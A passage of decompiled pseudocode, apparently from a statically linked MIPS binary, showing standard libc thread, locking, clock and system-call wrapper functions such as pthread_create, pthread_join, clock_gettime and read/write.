    if (param_1[2] != 0) {
      uVar2 = 0x109c;
      do {
        __syscall1_isra_0(uVar2,puVar3);
        puVar3 = (undefined4 *)0x0;
        uVar2 = 0xfa1;
      } while( true );
    }
  }
  syscall(0);
  __retval = (void *)(*(code *)*param_1)(param_1[1],param_1 + 3,0,0x10);
  pthread_exit(__retval);
}

// ---- start_c11 @ 00050b80 ----

void start_c11(undefined4 *param_1)

{
  void *__retval;
  
  __retval = (void *)(*(code *)*param_1)(param_1[1]);
  pthread_exit(__retval);
}

// ---- __do_cleanup_push @ 00050bc0 ----

void __do_cleanup_push(int param_1)

{
  int iVar1;
  undefined4 in_HW_ULR;
  
  iVar1 = getHWRegister(in_HW_ULR);
  *(undefined4 *)(param_1 + 8) = *(undefined4 *)(iVar1 + -0x7034);
  *(int *)(iVar1 + -0x7034) = param_1;
  return;
}

// ---- __do_cleanup_pop @ 00050bdc ----

void __do_cleanup_pop(int param_1)

{
  int iVar1;
  undefined4 in_HW_ULR;
  
  iVar1 = getHWRegister(in_HW_ULR);
  *(undefined4 *)(iVar1 + -0x7034) = *(undefined4 *)(param_1 + 8);
  return;
}

// ---- pthread_create @ 00050bf0 ----

int pthread_create(pthread_t *__newthread,pthread_attr_t *__attr,__start_routine *__start_routine,
                  void *__arg)

{
  undefined *puVar1;
  int *piVar2;
  pthread_t pVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  undefined4 extraout_v1;
  int iVar7;
  undefined *puVar8;
  uint uVar9;
  void *__addr;
  uint __len;
  int unaff_s5;
  undefined *__s;
  uint __len_00;
  undefined4 in_HW_ULR;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined4 local_d0;
  undefined4 local_cc;
  uint local_58;
  int local_54;
  uint local_50;
  int local_4c;
  int local_48;
  undefined4 local_44;
  undefined1 auStack_40 [16];
  undefined *local_30;
  
  memset(&local_58,0,0x24);
  puVar1 = PTR___libc_00090698;
  if (*PTR___libc_00090698 == '\0') {
    return 0x59;
  }
  iVar6 = getHWRegister(in_HW_ULR);
  if (PTR___libc_00090698[1] == '\0') {
    piVar2 = (int *)__ofl_lock();
    for (iVar7 = *piVar2; iVar7 != 0; iVar7 = *(int *)(iVar7 + 0x38)) {
      init_file_lock();
    }
    __ofl_unlock();
    init_file_lock(*(undefined4 *)PTR_dummy_file_000908c8,&local_d8,0);
    init_file_lock(*(undefined4 *)PTR_dummy_00090820);
    init_file_lock(*(undefined4 *)PTR___stderr_used_00090824);
    local_d8 = 0;
    local_d0 = 0;
    local_cc = 0;
    syscall(0);
    *(undefined **)(iVar6 + -0x7030) = PTR_dummy_tsd_000908cc;
    local_d4 = extraout_v1;
    dummy_0(2);
    puVar1[1] = 1;
  }
  if ((__attr != (pthread_attr_t *)0x0) && (__attr != (pthread_attr_t *)0xffffffff)) {
    memcpy(&local_58,__attr,0x24);
  }
  __acquire_ptc();
  puVar8 = PTR_dummy_000908d0;
  if ((__attr == (pthread_attr_t *)0x0) || (__attr == (pthread_attr_t *)0xffffffff)) {
    local_58 = *(uint *)PTR___default_stacksize_0009089c;
    local_54 = *(int *)PTR___default_guardsize_000908a0;
  }
  __len = local_58;
  local_30 = PTR___release_ptc_0009079c;
  iVar7 = *(int *)(puVar1 + 0x10);
  if (local_50 == 0) {
    iVar5 = *(int *)(puVar1 + 0x1c);
    uVar9 = (iVar5 + local_54) - 1U & -iVar5;
    __len_00 = iVar7 + local_58 + -1 + iVar5 + *(int *)PTR_dummy_000908d0 & -iVar5;
    __len = __len_00 + uVar9;
    if (uVar9 == 0) {
      __s = (undefined *)0x0;
      goto LAB_00051130;
    }
    __addr = mmap64((void *)0x0,__len,0,0x802,-1,0);
    if (__addr == (void *)0xffffffff) goto LAB_00051268;
    iVar7 = mprotect((void *)((int)__addr + uVar9),__len_00,3);
    __s = (undefined *)0x0;
    if ((iVar7 != 0) && (piVar2 = __errno_location(), *piVar2 != 0x59)) {
      munmap(__addr,__len);
      goto LAB_00051268;
    }
LAB_00051170:
    local_30 = (undefined *)((int)__addr + (__len - *(int *)puVar8));
    if (__s == (undefined *)0x0) {
      unaff_s5 = (int)__addr + uVar9;
      __s = local_30 + -*(int *)(puVar1 + 0x10);
    }
  }
  else {
    uVar9 = *(int *)PTR_dummy_000908d0 + iVar7;
    __s = (undefined *)(local_50 & 0xfffffff0);
    unaff_s5 = local_50 - local_58;
    if ((local_58 >> 3 <= uVar9) || (0x7ff < uVar9)) {
      __len = *(int *)(puVar1 + 0x1c) + -1 + uVar9 & -*(int *)(puVar1 + 0x1c);
LAB_00051130:
      __addr = mmap64((void *)0x0,__len,3,0x802,-1,0);
      if (__addr == (void *)0xffffffff) {
LAB_00051268:
        __release_ptc();
        return 0xb;
      }
      uVar9 = 0;
      goto LAB_00051170;
    }
    local_30 = __s + -*(int *)PTR_dummy_000908d0;
    __s = local_30 + -iVar7;
    memset(__s,0,uVar9);
    uVar9 = 0;
    if (local_30 == (undefined *)0x0) goto LAB_00051130;
    __addr = (void *)0x0;
  }
  pVar3 = __copy_tls((int)local_30 - *(int *)(puVar1 + 0x10));
  *(void **)(pVar3 + 0x24) = __addr;
  *(uint *)(pVar3 + 0x28) = __len;
  *(undefined **)(pVar3 + 0x2c) = __s;
  *(int *)(pVar3 + 0x30) = (int)__s - unaff_s5;
  *(uint *)(pVar3 + 0x34) = uVar9;
  *(pthread_t *)pVar3 = pVar3;
  *(undefined **)(pVar3 + 0x40) = local_30;
  *(undefined **)(pVar3 + 0x58) = puVar1 + 0x20;
  uVar4 = 2;
  if (local_4c != 0) {
    uVar4 = 3;
  }
  *(undefined4 *)(pVar3 + 0x18) = uVar4;
  *(pthread_t *)(pVar3 + 0x44) = pVar3 + 0x44;
  *(undefined4 *)(pVar3 + 0x68) = *(undefined4 *)(iVar6 + -0x7008);
  *(undefined4 *)(pVar3 + 0xc) = *(undefined4 *)(iVar6 + -0x7064);
  uVar9 = (uint)__s & 0xfffffffc;
  local_30 = (undefined *)(uVar9 - 0x1c);
  *(__start_routine **)(uVar9 - 0x1c) = __start_routine;
  *(void **)(uVar9 - 0x18) = __arg;
  *(uint *)(uVar9 - 0x14) = (uint)(local_48 != 0);
  __block_app_sigs(&local_d8);
  memcpy((void *)(uVar9 - 0x10),&local_d8,0x10);
  *(uint *)(uVar9 - 0xc) = *(uint *)(uVar9 - 0xc) & 0xfffffffe;
  __tl_lock();
  iVar7 = *(int *)(puVar1 + 4);
  *(int *)(puVar1 + 4) = iVar7 + 1;
  if (iVar7 == 0) {
    puVar1[3] = 1;
  }
  if (__attr == (pthread_attr_t *)0xffffffff) {
    puVar8 = PTR_LAB_0009076c + 0xb80;
  }
  else {
    puVar8 = PTR_LAB_0009076c + 0xaa0;
  }
  iVar7 = __clone(puVar8,local_30,0x7d0f00,local_30,pVar3 + 0x10,pVar3 + 0x7070,
                  PTR___thread_list_lock_000908ac);
  if (iVar7 < 0) {
    iVar7 = -0xb;
LAB_00051298:
    iVar6 = *(int *)(puVar1 + 4);
    *(int *)(puVar1 + 4) = iVar6 + -1;
    if (iVar6 + -1 == 0) {
      puVar1[3] = 0;
    }
  }
  else {
    if (local_48 != 0) {
      iVar7 = __syscall3(0x1040,*(undefined4 *)(pVar3 + 0x10),local_44,auStack_40);
      uVar4 = 3;
      if (iVar7 == 0) {
        uVar4 = 0;
      }
      iVar5 = a_swap(uVar9 - 0x14,uVar4);
      if (iVar5 == 2) {
        __wake_constprop_0();
      }
      if ((iVar7 != 0) && (__wait(uVar9 - 0x14,0,3,0), iVar7 < 0)) goto LAB_00051298;
    }
    iVar5 = *(int *)(iVar6 + -0x7068);
    *(int *)(pVar3 + 4) = iVar6 + -0x7070;
    *(int *)(pVar3 + 8) = iVar5;
    *(pthread_t *)(iVar5 + 4) = pVar3;
    *(pthread_t *)(*(int *)(pVar3 + 4) + 8) = pVar3;
  }
  __tl_unlock();
  __restore_sigs(&local_d8);
  __release_ptc();
  if (iVar7 < 0) {
    if (__addr != (void *)0x0) {
      munmap(__addr,__len);
    }
    iVar7 = -iVar7;
  }
  else {
    *__newthread = pVar3;
    iVar7 = 0;
  }
  return iVar7;
}

// ---- pthread_detach @ 000512cc ----

int pthread_detach(pthread_t __th)

{
  int iVar1;
  
  SYNC(0);
  iVar1 = *(int *)(__th + 0x18);
  if (iVar1 == 2) {
    *(int *)(__th + 0x18) = 3;
  }
  SYNC(0);
  if (iVar1 == 2) {
    return 0;
  }
  iVar1 = pthread_join(__th,(void **)0x0);
  return iVar1;
}

// ---- __pthread_timedjoin_np_time64 @ 0005132c ----

int __pthread_timedjoin_np_time64(int param_1,undefined4 *param_2,undefined4 param_3)

{
  undefined1 *in_zero;
  int iVar1;
  int iVar2;
  code *pcVar3;
  int local_38 [2];
  code *local_30;
  
  pthread_testcancel();
  pthread_setcancelstate(1,local_38);
  if (local_38[0] == 0) {
    pthread_setcancelstate(0,(int *)0x0);
  }
  iVar2 = 0;
  pcVar3 = (code *)PTR___timedwait_cp_000908dc;
  while (((iVar1 = *(int *)(param_1 + 0x18), iVar1 != 0 && (iVar2 != 0x91)) && (iVar2 != 0x16))) {
    if (2 < iVar1) {
      *in_zero = 0;
      trap(0);
    }
    local_30 = pcVar3;
    iVar2 = (*pcVar3)(param_1 + 0x18,iVar1,0,param_3,1);
    pcVar3 = local_30;
  }
  pthread_setcancelstate(local_38[0],(int *)0x0);
  if ((iVar2 != 0x91) && (iVar2 != 0x16)) {
    __tl_sync(param_1);
    if (param_2 != (undefined4 *)0x0) {
      *param_2 = *(undefined4 *)(param_1 + 0x38);
    }
    iVar2 = 0;
    if (*(void **)(param_1 + 0x24) != (void *)0x0) {
      munmap(*(void **)(param_1 + 0x24),*(size_t *)(param_1 + 0x28));
    }
  }
  return iVar2;
}

// ---- pthread_join @ 000514cc ----

int pthread_join(pthread_t __th,void **__thread_return)

{
  int iVar1;
  
  iVar1 = __pthread_timedjoin_np_time64(__th,__thread_return,0);
  return iVar1;
}

// ---- pthread_rwlock_rdlock @ 000514ec ----

int pthread_rwlock_rdlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  
  iVar1 = __pthread_rwlock_timedrdlock_time64(__rwlock,0);
  return iVar1;
}

// ---- a_fetch_add.isra.0 @ 00051508 ----

void a_fetch_add_isra_0(int *param_1,int param_2)

{
  SYNC(0);
  *param_1 = *param_1 + param_2;
  SYNC(0);
  return;
}

// ---- __pthread_rwlock_timedrdlock_time64 @ 00051530 ----

void __pthread_rwlock_timedrdlock_time64(pthread_rwlock_t *param_1,undefined4 param_2)

{
  int iVar1;
  uint extraout_v1;
  uint uVar2;
  
  iVar1 = pthread_rwlock_tryrdlock(param_1);
  if (iVar1 == 0x10) {
    iVar1 = 100;
    while (((iVar1 != 0 && ((param_1->__data).__lock != 0)) && ((param_1->__data).__nr_readers == 0)
           )) {
      SYNC(0);
      iVar1 = iVar1 + -1;
    }
    do {
      do {
        iVar1 = pthread_rwlock_tryrdlock(param_1);
        if (iVar1 != 0x10) {
          return;
        }
        uVar2 = (param_1->__data).__lock;
      } while ((uVar2 == 0) || ((uVar2 & 0x7fffffff) != 0x7fffffff));
      a_fetch_add_isra_0(&(param_1->__data).__nr_readers,1);
      SYNC(0);
      if (uVar2 == (param_1->__data).__lock) {
        (param_1->__data).__lock = uVar2 | extraout_v1;
      }
      SYNC(0);
      uVar2 = __timedwait(param_1,uVar2 | extraout_v1,0,param_2,
                          (param_1->__data).__readers_wakeup ^ 0x80);
      a_fetch_add_isra_0(&(param_1->__data).__nr_readers,0xffffffff);
    } while ((uVar2 & 0xfffffffb) == 0);
  }
  return;
}

// ---- pthread_rwlock_tryrdlock @ 000516bc ----

int pthread_rwlock_tryrdlock(pthread_rwlock_t *__rwlock)

{
  uint uVar1;
  uint uVar2;
  
  while( true ) {
    uVar1 = (__rwlock->__data).__lock;
    if ((uVar1 & 0x7fffffff) == 0x7fffffff) {
      return 0x10;
    }
    if ((uVar1 & 0x7fffffff) == 0x7ffffffe) break;
    SYNC(0);
    uVar2 = (__rwlock->__data).__lock;
    if (uVar1 == uVar2) {
      (__rwlock->__data).__lock = uVar1 + 1;
    }
    SYNC(0);
    if (uVar1 == uVar2) {
      return 0;
    }
  }
  return 0xb;
}

// ---- pthread_rwlock_unlock @ 00051728 ----
int pthread_rwlock_unlock(pthread_rwlock_t *__rwlock)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  
  do {
    uVar1 = (__rwlock->__data).__lock;
    iVar2 = 0;
    if (((uVar1 & 0x7fffffff) != 0x7fffffff) && ((uVar1 & 0x7fffffff) != 1)) {
      iVar2 = uVar1 - 1;
    }
    SYNC(0);
    uVar3 = (__rwlock->__data).__lock;
    if (uVar1 == uVar3) {
      (__rwlock->__data).__lock = iVar2;
    }
    SYNC(0);
  } while (uVar1 != uVar3);
  if ((iVar2 == 0) && (((__rwlock->__data).__nr_readers != 0 || ((int)uVar1 < 0)))) {
    syscall(0);
  }
  return 0;
}

// ---- pthread_rwlock_wrlock @ 000517e8 ----

int pthread_rwlock_wrlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  
  iVar1 = __pthread_rwlock_timedwrlock_time64(__rwlock,0);
  return iVar1;
}

// ---- pthread_setcancelstate @ 00051804 ----

int pthread_setcancelstate(int __state,int *__oldstate)

{
  int iVar1;
  undefined4 in_HW_ULR;
  
  iVar1 = 0x16;
  if ((uint)__state < 3) {
    iVar1 = getHWRegister(in_HW_ULR);
    if (__oldstate != (int *)0x0) {
      *__oldstate = (uint)*(byte *)(iVar1 + -0x7050);
    }
    *(char *)(iVar1 + -0x7050) = (char)__state;
    iVar1 = 0;
  }
  return iVar1;
}

// ---- pthread_sigmask @ 00051840 ----
int pthread_sigmask(int __how,__sigset_t *__newmask,__sigset_t *__oldmask)

{
  int iVar1;
  
  if ((__newmask == (__sigset_t *)0x0) || (iVar1 = 0x16, __how - 1U < 3)) {
    syscall(0);
    iVar1 = 0x1063;
  }
  return iVar1;
}

// ---- dummy @ 000518b4 ----

void dummy(void)

{
  return;
}

// ---- pthread_testcancel @ 000518bc ----
void pthread_testcancel(void)

{
  dummy();
  return;
}

// ---- dummy @ 000518d8 ----

void dummy(void)

{
  return;
}

// ---- handler @ 000518e0 ----

void handler(void)

{
  undefined *puVar1;
  undefined *puVar2;
  int *piVar3;
  int iVar4;
  undefined4 in_HW_ULR;
  
  iVar4 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar4 + -0x7060) == *(int *)(PTR_DAT_00090148 + -0x2ef0)) {
    piVar3 = __errno_location();
    puVar1 = PTR_DAT_00090148;
    iVar4 = *piVar3;
    sem_post((sem_t *)(PTR_DAT_00090148 + -0x2f18));
    puVar2 = PTR_DAT_00090148;
    sem_wait((sem_t *)(PTR_DAT_00090148 + -0x2f08));
    (**(code **)(PTR_DAT_00090148 + -0x2ef4))(*(undefined4 *)(PTR_DAT_00090148 + -0x2ef8));
    sem_post((sem_t *)(puVar1 + -0x2f18));
    sem_wait((sem_t *)(puVar2 + -0x2f08));
    sem_post((sem_t *)(puVar1 + -0x2f18));
    *piVar3 = iVar4;
  }
  return;
}

// ---- __synccall @ 000519f4 ----
void __synccall(code *param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  int iVar6;
  sem_t *__sem;
  undefined4 in_HW_ULR;
  undefined *local_148;
  undefined1 auStack_144 [128];
  undefined4 local_c4;
  undefined1 auStack_bc [128];
  int local_3c;
  sem_t *local_38;
  code *local_34;
  
  memset(auStack_144,0,0x88);
  local_148 = PTR_LAB_0009076c + 0x18e0;
  local_c4 = 0x10000000;
  iVar6 = getHWRegister(in_HW_ULR);
  __block_app_sigs(auStack_bc);
  __tl_lock();
  __block_all_sigs(0);
  pthread_setcancelstate(1,&local_3c);
  puVar1 = PTR_DAT_00090148;
  sem_init((sem_t *)(PTR_DAT_00090148 + -0x2f08),0,0);
  puVar2 = PTR_DAT_00090148;
  sem_init((sem_t *)(PTR_DAT_00090148 + -0x2f18),0,0);
  puVar3 = PTR_DAT_00090148;
  if (*(int *)(PTR___libc_00090698 + 4) != 0) {
    iVar5 = 0x107e;
    syscall(0);
    if (param_4 != 0) {
      iVar5 = -0x107e;
    }
    if (*(int *)(iVar6 + -0x7060) == iVar5) {
      *(code **)(PTR_DAT_00090148 + -0x2ef4) = param_1;
      *(undefined4 *)(puVar3 + -0x2ef8) = param_2;
      memset(auStack_144,-1,0x80);
      local_34 = (code *)PTR___libc_sigaction_000907e8;
      __libc_sigaction(0x22,&local_148,0);
      puVar4 = PTR_DAT_00090148;
      local_38 = (sem_t *)PTR_DAT_00090148;
      if (*(int *)(iVar6 + -0x7068) != iVar6 + -0x7070) {
        *(undefined4 *)(PTR_DAT_00090148 + -0x2ef0) =
             *(undefined4 *)(*(int *)(iVar6 + -0x7068) + 0x10);
        syscall(0);
        param_1 = (code *)(PTR_LAB_0009076c + 0x18d8);
        *(code **)(puVar3 + -0x2ef4) = param_1;
      }
      *(undefined4 *)(puVar4 + -0x2ef0) = 0;
      __sem = (sem_t *)(puVar1 + -0x2f08);
      for (iVar6 = 0; iVar6 != 0; iVar6 = iVar6 + 1) {
        local_38 = __sem;
        sem_post(__sem);
        sem_wait((sem_t *)(puVar2 + -0x2f18));
        __sem = local_38;
      }
      local_148 = (undefined *)0x1;
      (*local_34)(0x22,&local_148,0);
    }
  }
  (*param_1)(param_2);
  for (iVar6 = 0; iVar6 != 0; iVar6 = iVar6 + 1) {
    sem_post((sem_t *)(puVar1 + -0x2f08));
  }
  for (iVar6 = 0; iVar6 != 0; iVar6 = iVar6 + 1) {
    sem_wait((sem_t *)(puVar2 + -0x2f18));
  }
  sem_destroy((sem_t *)(puVar2 + -0x2f18));
  sem_destroy((sem_t *)(puVar1 + -0x2f08));
  pthread_setcancelstate(local_3c,(int *)0x0);
  __tl_unlock();
  __restore_sigs(auStack_bc);
  return;
}

// ---- a_fetch_add.constprop.0 @ 00051db4 ----

void a_fetch_add_constprop_0(int param_1)

{
  SYNC(0);
  *(int *)(PTR_DAT_00090148 + -0x2eec) = *(int *)(PTR_DAT_00090148 + -0x2eec) + param_1;
  SYNC(0);
  return;
}

// ---- __vm_wait @ 00051dec ----

void __vm_wait(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  
  puVar1 = PTR_DAT_00090148;
  puVar2 = PTR_DAT_00090148 + -0x2ee8;
  puVar3 = PTR_DAT_00090148 + -0x2eec;
  while (*(int *)(puVar1 + -0x2eec) != 0) {
    __wait(puVar3,puVar2,*(int *)(puVar1 + -0x2eec),1);
  }
  return;
}

// ---- __vm_lock @ 00051e6c ----

void __vm_lock(void)

{
  a_fetch_add_constprop_0(1);
  return;
}

// ---- __vm_unlock @ 00051e8c ----

int __vm_unlock(void)

{
  int iVar1;
  int iVar2;
  int in_a3;
  
  iVar1 = a_fetch_add_constprop_0(0xffffffff);
  if ((iVar1 == 1) && (*(int *)(PTR_DAT_00090148 + -0x2ee8) != 0)) {
    iVar1 = 0x108e;
    syscall(0);
    iVar2 = 0x108e;
    if (in_a3 != 0) {
      iVar2 = -0x108e;
    }
    if (iVar2 == -0x59) {
      iVar1 = 0x108e;
      syscall(0);
    }
  }
  return iVar1;
}

// ---- __syscall2 @ 00051f30 ----

int __syscall2(int param_1)

{
  syscall(0);
  if ((param_1 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- a_cas_p.isra.0 @ 00051f60 ----

void a_cas_p_isra_0(int *param_1,int param_2,int param_3)

{
  SYNC(0);
  if (param_2 == *param_1) {
    *param_1 = param_3;
  }
  SYNC(0);
  return;
}

// ---- cgt_init @ 00051f8c ----

undefined4 cgt_init(undefined4 param_1,undefined4 param_2)

{
  undefined *puVar1;
  code *UNRECOVERED_JUMPTABLE;
  undefined4 uVar2;
  
  puVar1 = PTR_DAT_0008ffd0;
  UNRECOVERED_JUMPTABLE = (code *)__vdsosym(PTR_DAT_0008ffd0 + -0x2bc0,PTR_DAT_0008ffd0 + -0x2bd8);
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    UNRECOVERED_JUMPTABLE = (code *)__vdsosym(puVar1 + -0x2bc0,PTR_DAT_0008ffd0 + -0x2bb4);
    if (UNRECOVERED_JUMPTABLE != (code *)0x0) {
      a_cas_p_isra_0(PTR_DAT_00090148 + -0x2ee4,0);
      UNRECOVERED_JUMPTABLE = (code *)(PTR_LAB_0009076c + 0x20a8);
    }
  }
  a_cas_p_isra_0(PTR_PTR_0008ff24 + -0x1b0,PTR_LAB_0009076c + 0x1f8c);
  if (UNRECOVERED_JUMPTABLE != (code *)0x0) {
    uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2);
    return uVar2;
  }
  return 0xffffffa7;
}

// ---- cgt_time32_wrap @ 000520a8 ----

int cgt_time32_wrap(undefined4 param_1,int *param_2)

{
  int iVar1;
  int local_10;
  int local_c;
  
  iVar1 = (**(code **)(PTR_DAT_00090148 + -0x2ee4))(param_1,&local_10);
  if (iVar1 == 0) {
    if (local_10 < 0) {
      a_cas_p_isra_0(PTR_PTR_0008ff24 + -0x1b0,PTR_LAB_0009076c + 0x20a8,0);
      iVar1 = -0x59;
    }
    else {
      param_2[1] = local_10;
      *param_2 = local_10 >> 0x1f;
      param_2[3] = local_c;
    }
  }
  return iVar1;
}

// ---- __clock_gettime64 @ 0005213c ----

void __clock_gettime64(int param_1,int *param_2)

{
  int iVar1;
  int iVar2;
  int local_20;
  int local_1c;
  
  if (*(code **)(PTR_PTR_0008ff24 + -0x1b0) != (code *)0x0) {
    iVar1 = (**(code **)(PTR_PTR_0008ff24 + -0x1b0))();
    if (iVar1 == 0) {
      return;
    }
    iVar2 = -0x16;
    if (iVar1 == -0x16) goto LAB_000521cc;
  }
  iVar2 = __syscall2(0x1133,param_1,param_2);
  if (iVar2 != -0x59) {
LAB_000521cc:
    __syscall_ret(iVar2);
    return;
  }
  iVar1 = __syscall2(0x10a7,param_1,&local_20);
  if (iVar1 == -0x59) {
    if (param_1 != 0) goto LAB_0005228c;
    iVar1 = __syscall2(0xfee,&local_20,0);
    local_1c = local_1c * 1000;
  }
  if (iVar1 == 0) {
    param_2[1] = local_20;
    *param_2 = local_20 >> 0x1f;
    param_2[3] = local_1c;
    return;
  }
LAB_0005228c:
  __syscall_ret(iVar1);
  return;
}

// ---- __time64 @ 000522a4 ----

void __time64(undefined4 *param_1)

{
  undefined4 local_18;
  undefined4 local_14;
  
  __clock_gettime64(0,&local_18);
  if (param_1 != (undefined4 *)0x0) {
    param_1[1] = local_14;
    *param_1 = local_18;
  }
  return;
}

// ---- _exit @ 000522fc ----

void _exit(int __status)

{
  undefined4 uVar1;
  int in_a3;
  
  _Exit(__status);
  syscall(0);
  if (in_a3 == 0) {
    uVar1 = 0xfc1;
  }
  else {
    uVar1 = 0xfffff03f;
  }
  __syscall_ret(uVar1);
  return;
}

// ---- access @ 00052320 ----

int access(char *__name,int __type)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfc1;
  }
  else {
    uVar2 = 0xfffff03f;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- chdir @ 00052360 ----

int chdir(char *__path)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfac;
  }
  else {
    uVar2 = 0xfffff054;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- close @ 000523a0 ----

int close(int __fd)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = dummy();
  iVar2 = __syscall_cp(0xfa6,uVar1,0,0,0,0,0);
  if (iVar2 == -4) {
    iVar2 = 0;
  }
  iVar2 = __syscall_ret(iVar2);
  return iVar2;
}

// ---- dup2 @ 00052418 ----

int dup2(int __fd,int __fd2)

{
  int iVar1;
  int in_a3;
  
  do {
    syscall(0);
    iVar1 = 0xfdf;
    if (in_a3 != 0) {
      iVar1 = -0xfdf;
    }
  } while (iVar1 == -0x10);
  iVar1 = __syscall_ret(iVar1);
  return iVar1;
}

// ---- ftruncate64 @ 0005245c ----

int ftruncate64(int __fd,__off_t __length)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x1074;
  }
  else {
    uVar2 = 0xffffef8c;
  }
  iVar1 = __syscall_ret(uVar2,0);
  return iVar1;
}

// ---- getpgid @ 000524a0 ----

__pid_t getpgid(__pid_t __pid)

{
  __pid_t _Var1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x1024;
  }
  else {
    uVar2 = 0xffffefdc;
  }
  _Var1 = __syscall_ret(uVar2);
  return _Var1;
}

// ---- getpgrp @ 000524e0 ----
__pid_t getpgrp(void)

{
  __pid_t _Var1;
  int in_a3;
  
  _Var1 = 0x1024;
  syscall(0);
  if (in_a3 != 0) {
    _Var1 = -0x1024;
  }
  return _Var1;
}

// ---- getpid @ 00052508 ----
__pid_t getpid(void)

{
  __pid_t _Var1;
  int in_a3;
  
  _Var1 = 0xfb4;
  syscall(0);
  if (in_a3 != 0) {
    _Var1 = -0xfb4;
  }
  return _Var1;
}

// ---- getppid @ 0005252c ----
__pid_t getppid(void)

{
  __pid_t _Var1;
  int in_a3;
  
  _Var1 = 0xfe0;
  syscall(0);
  if (in_a3 != 0) {
    _Var1 = -0xfe0;
  }
  return _Var1;
}

// ---- lseek64 @ 00052550 ----

__off64_t lseek64(int __fd,__off64_t __offset,int __whence)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 in_a2;
  undefined4 in_a3;
  undefined1 auStackX_0 [16];
  undefined4 local_10;
  undefined4 local_c;
  
  syscall(0);
  if (auStackX_0 == (undefined1 *)0x10) {
    uVar2 = 0x102c;
  }
  else {
    uVar2 = 0xffffefd4;
  }
  iVar1 = __syscall_ret(uVar2,in_a2,in_a3);
  uVar2 = 0xffffffff;
  uVar3 = 0xffffffff;
  if (iVar1 == 0) {
    uVar2 = local_10;
    uVar3 = local_c;
  }
  return CONCAT44(uVar2,uVar3);
}

// ---- read @ 000525dc ----

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0xfa3,__fd,__buf,__nbytes,0,0,0);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- readlink @ 00052630 ----

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  ssize_t sVar1;
  int iVar2;
  int in_a3;
  char acStack_10 [12];
  
  if (__len == 0) {
    __len = 1;
    __buf = acStack_10;
  }
  syscall(0);
  iVar2 = 0xff5;
  if (in_a3 != 0) {
    iVar2 = -0xff5;
  }
  if ((acStack_10 == __buf) && (0 < iVar2)) {
    iVar2 = 0;
  }
  sVar1 = __syscall_ret(iVar2,__buf,__len);
  return sVar1;
}

// ---- setpgid @ 000526a8 ----

int setpgid(__pid_t __pid,__pid_t __pgid)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfd9;
  }
  else {
    uVar2 = 0xfffff027;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- setsid @ 000526e8 ----
__pid_t setsid(void)

{
  __pid_t _Var1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  uVar2 = 0xfe2;
  if (in_a3 != 0) {
    uVar2 = 0xfffff01e;
  }
  _Var1 = __syscall_ret(uVar2);
  return _Var1;
}

// ---- sleep @ 00052720 ----

uint sleep(uint __seconds)

{
  int iVar1;
  uint uVar2;
  undefined4 local_18;
  uint local_14;
  undefined4 local_10;
  undefined4 local_c;
  
  local_10 = 0;
  local_c = 0;
  local_18 = 0;
  local_14 = __seconds;
  iVar1 = __nanosleep_time64(&local_18);
  uVar2 = 0;
  if (iVar1 != 0) {
    uVar2 = local_14;
  }
  return uVar2;
}

// ---- symlink @ 00052774 ----

int symlink(char *__from,char *__to)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xff3;
  }
  else {
    uVar2 = 0xfffff00d;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- unlink @ 000527b4 ----

int unlink(char *__name)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfaa;
  }
  else {
    uVar2 = 0xfffff056;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- usleep @ 000527f4 ----
int usleep(__useconds_t __useconds)

{
  int iVar1;
  undefined4 local_18;
  uint local_14;
  undefined4 local_10;
  int local_c;
  
  local_14 = __useconds / 1000000;
  local_10 = 0;
  local_18 = 0;
  local_c = (__useconds % 1000000) * 1000;
  iVar1 = __nanosleep_time64(&local_18);
  return iVar1;
}

// ---- write @ 0005286c ----

ssize_t write(int __fd,void *__buf,size_t __n)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0xfa4,__fd,__buf,__n,0,0,0);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- isalnum @ 000528c0 ----

int isalnum(int param_1)

{
  uint uVar1;
  
  uVar1 = 1;
  if (0x19 < (param_1 | 0x20U) - 0x61) {
    uVar1 = (uint)(param_1 - 0x30U < 10);
  }
  return uVar1;
}

// ---- tolower @ 000528e4 ----

int tolower(int __c)

{
  if (__c - 0x41U < 0x1a) {
